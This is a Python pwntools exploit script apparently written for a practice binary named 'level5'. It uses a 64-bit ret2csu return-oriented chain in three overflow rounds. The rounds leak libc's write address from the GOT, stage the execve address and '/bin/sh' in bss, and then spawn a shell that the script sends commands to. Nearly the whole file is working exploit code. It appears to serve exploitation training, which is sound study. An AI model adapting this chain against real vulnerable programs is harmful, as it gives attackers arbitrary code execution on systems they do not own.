#!/usr/bin/env python3
"""64-bit ret2csu on level5: leak libc write, stage execve in bss, then call [bss].

Native run: Ubuntu/WSL2 x86_64, glibc 2.43. Run beside ./level5.
Each CSU call is one overflow round returning to main; pipe synchronization is
intentionally generous (1 second) because each round is serviced by a new read.
"""
from pwn import *
import subprocess
import time

context.arch = "amd64"
context.os = "linux"
context.log_level = "error"
t0 = time.time()


def mark(msg):
    print(f"[{time.time() - t0:6.2f}s] {msg}", flush=True)


main = 0x400587
csu_end = 0x40061A
csu_front = 0x400600
write_got = 0x601018
read_got = 0x601020
bss = 0x601040
fake_rbp = b"b" * 8

libc_path = next(
    tok
    for line in subprocess.check_output(["ldd", "./level5"], text=True).splitlines()
    if "libc.so.6" in line
    for tok in line.split()
    if tok.startswith("/")
)
libc = ELF(libc_path, checksec=False)
mark("libc=" + libc_path)


def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload = b"a" * 0x80 + fake_rbp + p64(csu_end)
    payload += p64(rbx) + p64(rbp) + p64(r12)
    payload += p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front) + b"a" * 0x38 + p64(last)
    mark(
        f"csu payload len={len(payload)} r12={hex(r12)} r13={hex(r13)} "
        f"r14={hex(r14)} r15={hex(r15)} last={hex(last)}"
    )
    return payload


io = process("./level5")
mark("process started pid=" + str(io.pid))
assert io.recvuntil(b"Hello, World\n", timeout=5).endswith(b"Hello, World\n")

# Round 1: write(1, write_got, 8).
io.send(csu(0, 1, write_got, 8, write_got, 1, main))
mark("round1 payload sent")
raw = io.recvn(8, timeout=5)
mark("leak raw len=" + str(len(raw)) + " hex=" + raw.hex())
assert len(raw) == 8
write_real = u64(raw)
libc_base = write_real - libc.symbols["write"]
execve_addr = libc_base + libc.symbols["execve"]
mark("write_real=" + hex(write_real) + " base=" + hex(libc_base) + " aligned=" + str(libc_base & 0xFFF == 0))
assert (libc_base & 0xFFF) == 0
assert io.recvuntil(b"Hello, World\n", timeout=5).endswith(b"Hello, World\n")

# Round 2: read(0, bss, 16), then supply the data consumed by that new read.
io.send(csu(0, 1, read_got, 16, bss, 0, main))
mark("round2 payload sent; wait 1s for main read -> csu read")
time.sleep(1.0)
stage = p64(execve_addr) + b"/bin/sh\x00"
io.send(stage)
mark("stage data sent len=" + str(len(stage)))
assert io.recvuntil(b"Hello, World\n", timeout=8).endswith(b"Hello, World\n")
mark("after round2 banner received")

# Round 3: call [bss] = execve(bss+8, NULL, NULL).
io.send(csu(0, 1, bss, 0, 0, bss + 8, main))
mark("round3 payload sent")
time.sleep(1.5)
io.send(b"echo HELLO_FROM_MY_RET2CSU; pwd; whoami; exit\n")
mark("shell commands sent")
out = io.recvall(timeout=6)
mark("captured bytes=" + repr(out))
assert b"HELLO_FROM_MY_RET2CSU" in out and b"chenxin" in out and b"ret2csu" in out
mark("exit status=" + str(io.poll(block=False)))
